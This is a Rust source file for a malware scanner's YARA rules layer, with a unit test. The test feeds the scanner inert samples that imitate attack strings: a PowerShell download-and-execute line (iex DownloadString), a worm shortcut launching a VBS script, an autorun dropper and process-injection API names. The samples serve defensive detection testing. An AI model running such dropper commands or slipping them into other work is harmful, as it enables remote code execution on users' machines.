//! YARA rules layer (yara-x, pure Rust): pattern matching that
//! catches variants whose hash changed. Starter rules are bundled
//! from signatures/yara/jagapc.yar; sigpack delivery can replace
//! them later without a client change to this interface.

use std::path::Path;
use std::sync::OnceLock;

pub const YARA_MAX_BYTES: u64 = 16 * 1024 * 1024;
const RULES_SRC: &str = include_str!("../../signatures/yara/jagapc.yar");

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct YaraHit {
    pub rule: String,
    pub danger: bool,
    pub description: String,
}

fn rules() -> Option<&'static yara_x::Rules> {
    static RULES: OnceLock<Option<yara_x::Rules>> = OnceLock::new();
    RULES
        .get_or_init(|| yara_x::compile(RULES_SRC).ok())
        .as_ref()
}

pub fn scan_bytes(data: &[u8]) -> Vec<YaraHit> {
    let Some(rules) = rules() else { return Vec::new() };
    let mut scanner = yara_x::Scanner::new(rules);
    let Ok(results) = scanner.scan(data) else {
        return Vec::new();
    };
    results
        .matching_rules()
        .map(|rule| {
            let mut danger = false;
            let mut description = String::new();
            for (key, value) in rule.metadata() {
                if let yara_x::MetaValue::String(s) = value {
                    match key {
                        "severity" => danger = s == "danger",
                        "description" => description = s.to_string(),
                        _ => {}
                    }
                }
            }
            YaraHit {
                rule: rule.identifier().to_string(),
                danger,
                description,
            }
        })
        .collect()
}

pub fn scan_file(path: &Path, size: u64) -> Vec<YaraHit> {
    if size > YARA_MAX_BYTES {
        return Vec::new();
    }
    match std::fs::read(path) {
        Ok(data) => scan_bytes(&data),
        Err(_) => Vec::new(), // vanished mid-scan: never fatal
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rules_compile_and_match() {
        let lnk = [
            &[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00][..],
            b"wscript.exe virus.vbs attrib +h".as_slice(),
        ]
        .concat();
        let hits = scan_bytes(&lnk);
        assert!(hits.iter().any(|h| h.rule == "JagaPC_Shortcut_Worm_Lnk" && h.danger));

        let script = b"powershell -EncodedCommand AAAA; iex(DownloadString('http://x'))";
        let hits = scan_bytes(script);
        assert!(hits.iter().any(|h| h.rule == "JagaPC_Script_Dropper" && h.danger));

        let autorun = b"[autorun]\nopen=virus.exe\n";
        let hits = scan_bytes(autorun);
        assert!(hits.iter().any(|h| h.rule == "JagaPC_Autorun_Dropper"));

        let pe = [b"MZ".as_slice(), b"VirtualAllocEx WriteProcessMemory CreateRemoteThread".as_slice()].concat();
        let hits = scan_bytes(&pe);
        assert!(hits.iter().any(|h| h.rule == "JagaPC_PE_Process_Injection" && !h.danger));

        assert!(scan_bytes(b"dokumen biasa, tidak ada apa-apa").is_empty());
    }
}
